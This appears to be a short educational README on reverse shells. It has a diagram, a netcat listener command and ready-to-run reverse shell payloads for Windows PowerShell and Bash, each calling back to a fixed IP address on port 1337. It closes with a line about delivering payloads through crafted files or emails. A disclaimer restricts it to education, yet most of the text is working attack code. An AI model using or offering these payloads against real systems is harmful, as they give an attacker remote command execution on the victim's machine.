# reverseShell
reverse shell is scaryyyyyy
 
> **For education and awareness only. Gaining access to someone else's computer without permission is illegal.**


### Normal SSH (client → server)
```
[your computer] ──────────────────► [remote computer]
```

### Reverse Shell (target connects back to attacker)
```
[attacker] ◄──── reverse shell ──── [target]
```
Direct connection from attacker → target is blocked by the router/firewall, so the target initiates the connection instead.

### How it works

**Step 1 — Attacker listens (netcat)**
> "netcat is a swiss army knife of networking"

```bash
nc -lvp 1337
```

**Step 2 — Payload runs on target**

Windows:
```powershell
$sm=(New-Object Net.Sockets.TCPClient("11.10.17.1",1337)).GetStream();
[byte[]]$bt=0..255|%{0};
while(($i=$sm.Read($bt,0,$bt.Length)) -ne 0){
  $d=(New-Object Text.ASCIIEncoding).GetString($bt,0,$i);
  $st=([text.encoding]::ASCII).GetBytes((iex $d 2>&1));
  $sm.Write($st,0,$st.Length)
}
```

Linux/Bash:
```bash
/bin/bash -i >& /dev/tcp/11.10.17.1/1337 0>&1
```

You can execute scripts by exploiting operating system or PDF vulnerabilities, often by sending specially crafted files or emails that trigger malicious code when opened.